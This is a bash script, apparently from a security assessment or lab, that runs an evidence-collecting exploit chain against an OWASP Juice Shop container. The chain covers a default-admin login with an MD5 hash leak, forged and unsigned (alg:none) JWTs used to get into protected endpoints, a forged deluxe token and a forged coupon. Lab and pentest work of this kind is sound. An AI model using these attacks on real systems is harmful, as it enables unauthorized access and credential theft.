#!/usr/bin/env bash
# Атакувальний контейнер (мережа jsnet), репо в /work. Докази -> /work/artifacts/evidence
set -u
TARGET=${TARGET:-http://juiceshop:3000}
EX=/work/exploits; OUT=/work/artifacts/${EVDIR:-evidence}; mkdir -p "$OUT"
echo "== Очікування $TARGET =="
for i in $(seq 1 90); do curl -sf "$TARGET/rest/admin/application-version">/dev/null 2>&1 && { echo "up"; break; }; sleep 2; done
curl -s "$TARGET/rest/admin/application-version" > "$OUT/00-version.json"; cat "$OUT/00-version.json"; echo

# ================= V1: витік MD5-хеша через whoami?fields=password =================
{
echo "### V1 — Password Hash Leak (MD5, CWE-916/327)"
echo "# Логін відомими дефолтними кредами admin (admin123)"
echo '$ POST /rest/user/login {admin@juice-sh.op/admin123}'
LOGIN=$(curl -s -X POST "$TARGET/rest/user/login" -H 'Content-Type: application/json' -d '{"email":"admin@juice-sh.op","password":"admin123"}')
echo "$LOGIN"
TOK=$(echo "$LOGIN" | jq -r '.authentication.token')
echo; echo '$ GET /rest/user/whoami?fields=id,email,password  (Cookie: token=...)'
curl -sv "$TARGET/rest/user/whoami?fields=id,email,password" -b "token=$TOK" 2>&1
echo; echo "# Локальна перевірка: MD5('admin123')"
node -e "console.log(require('crypto').createHash('md5').update('admin123').digest('hex'))"
} > "$OUT/V1_hash_leak.txt" 2>&1
echo "-- V1 --"; grep -i 'password\|0192023a' "$OUT/V1_hash_leak.txt" | head

# ================= Базова лінія: без токена =================
{
echo "### Baseline — /api/Users без токена (очікувано 401)"
echo '$ GET /api/Users'
curl -sv "$TARGET/api/Users" 2>&1
} > "$OUT/00-baseline-no-token.txt" 2>&1

# ================= V2: Forged Signed JWT =================
T2=$(node "$EX/v2_forge_signed_jwt.js" rsa_lord@juice-sh.op)
{
echo "### V2 — Forged Signed JWT (CWE-321/347)"
echo "# Підроблений токен на rsa_lord@juice-sh.op, підписаний ВІДОМИМ privateKey"
echo '$ GET /rest/user/whoami?fields=id,email,role  (Cookie: token=<forged>)'
curl -sv "$TARGET/rest/user/whoami?fields=id,email,role" -b "token=$T2" 2>&1
echo; echo '$ GET /api/Users  (Authorization: Bearer <forged>)  — ендпоінт за isAuthorized'
curl -s -o /dev/null -w "HTTP %{http_code}\n" "$TARGET/api/Users" -H "Authorization: Bearer $T2" 2>&1
} > "$OUT/V2_forged_signed_jwt.txt" 2>&1
echo "-- V2 --"; grep -i 'rsa_lord\|HTTP ' "$OUT/V2_forged_signed_jwt.txt" | head

# ================= V3: Unsigned JWT (alg:none) =================
T3=$(node "$EX/v3_unsigned_jwt.js" jwtn3d@juice-sh.op)
{
echo "### V3 — Unsigned JWT (alg:none, CWE-347)"
echo '$ GET /rest/user/whoami?fields=id,email  (Cookie: token=<alg:none>)'
curl -sv "$TARGET/rest/user/whoami?fields=id,email" -b "token=$T3" 2>&1
echo; echo '$ GET /api/Users (Authorization: Bearer <alg:none>)'
curl -s -o /dev/null -w "HTTP %{http_code}\n" "$TARGET/api/Users" -H "Authorization: Bearer $T3" 2>&1
} > "$OUT/V3_unsigned_jwt.txt" 2>&1
echo "-- V3 --"; grep -i 'jwtn3d\|HTTP \|"email"' "$OUT/V3_unsigned_jwt.txt" | head

# ================= V5: Forged deluxe JWT =================
T5=$(node "$EX/v5_forge_deluxe.js" attacker@juice-sh.op)
{
echo "### V5 — Forged deluxe JWT (CWE-321/347)"
echo "# role=deluxe + deluxeToken, обчислений ВІДОМИМ privateKey"
echo '$ GET /rest/user/whoami?fields=email,role,deluxeToken  (Cookie: token=<forged deluxe>)'
curl -sv "$TARGET/rest/user/whoami?fields=email,role,deluxeToken" -b "token=$T5" 2>&1
} > "$OUT/V5_forged_deluxe.txt" 2>&1
echo "-- V5 --"; grep -i 'deluxe\|"role"\|"email"' "$OUT/V5_forged_deluxe.txt" | head

# ================= V4: Forged Coupon =================
node "$EX/v4_forge_coupon.js" 80 > "$OUT/V4_forged_coupon.txt" 2>&1
echo "-- V4 --"; cat "$OUT/V4_forged_coupon.txt"

echo "V6: захардкоджений HMAC-ключ lib/insecurity.ts:42 (gitleaks.json, semgrep.sarif)" > "$OUT/V6_hardcoded_hmac.txt"
echo; echo "== ГОТОВО =="; ls -la "$OUT"
